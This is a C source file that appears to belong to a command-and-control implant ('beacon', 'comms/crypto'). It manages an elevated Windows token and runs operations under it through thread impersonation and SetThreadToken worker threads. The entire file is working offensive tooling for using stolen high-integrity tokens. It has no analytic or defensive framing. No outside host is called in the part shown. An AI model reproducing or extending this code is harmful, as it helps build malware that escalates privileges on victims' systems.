#include "../../include/prism.h"

// Elevation primitives: token store + scoped impersonation + worker-thread
// impersonation. The beacon thread is NEVER impersonated across loop phases
// (the original AV root cause). Modules that obtain a High-IL token store it
// here via prism_set_elevated_token; callers use prism_with_elevated_token
// for tight IL-gated one-shots. Do NOT call comms/crypto from inside the
// scoped callback — those faulted under impersonation before.

static HANDLE g_elev_token = NULL;
static DWORD  g_elev_pid   = 0;

HANDLE prism_get_elevated_token(void) { return g_elev_token; }
DWORD  prism_get_elevated_pid(void)   { return g_elev_pid; }

void prism_set_elevated_token(HANDLE tok, DWORD pid) {
    if (g_elev_token) CloseHandle(g_elev_token);
    g_elev_token = tok;
    g_elev_pid   = pid;
}

void prism_clear_elevated_token(void) {
    if (g_elev_token) { CloseHandle(g_elev_token); g_elev_token = NULL; }
    g_elev_pid = 0;
}

BOOL prism_with_elevated_token(ELEVATED_OP op, void* ctx) {
    if (!g_elev_token) { op(ctx); return FALSE; }
    BOOL elevated = FALSE;
    __try {
        if (ImpersonateLoggedOnUser(g_elev_token)) {
            elevated = TRUE;
            op(ctx);
            RevertToSelf();
        } else {
            op(ctx);
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        RevertToSelf();
    }
    return elevated;
}

typedef struct {
    HANDLE       token;
    ELEVATED_OP  op;
    void*        ctx;
    BOOL         elevated;
} ELEV_THREAD_ARG;

static DWORD WINAPI elev_worker_thread(LPVOID p) {
    ELEV_THREAD_ARG* a = (ELEV_THREAD_ARG*)p;
    __try {
        if (SetThreadToken(NULL, a->token)) {
            a->elevated = TRUE;
            a->op(a->ctx);
        } else {
            a->op(a->ctx);
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) { }
    DWORD ret = a->elevated ? 1 : 0;
    HeapFree(GetProcessHeap(), 0, a);
    return ret;
}

BOOL prism_run_elevated_threaded(ELEVATED_OP op, void* ctx, DWORD timeout_ms) {
    if (!g_elev_token) { op(ctx); return FALSE; }
    ELEV_THREAD_ARG* a = (ELEV_THREAD_ARG*)HeapAlloc(GetProcessHeap(),
                                                     HEAP_ZERO_MEMORY, sizeof(ELEV_THREAD_ARG));
    if (!a) { op(ctx); return FALSE; }
    a->token = g_elev_token; a->op = op; a->ctx = ctx;
    HANDLE h = CreateThread(NULL, 0, elev_worker_thread, a, 0, NULL);
    if (!h) { HeapFree(GetProcessHeap(), 0, a); op(ctx); return FALSE; }
    DWORD w = WaitForSingleObject(h, timeout_ms);
    BOOL elevated = FALSE;
    if (w == WAIT_OBJECT_0) {
        DWORD code = 0; GetExitCodeThread(h, &code);
        elevated = (code == 1);
    }
    CloseHandle(h);
    return elevated;
}
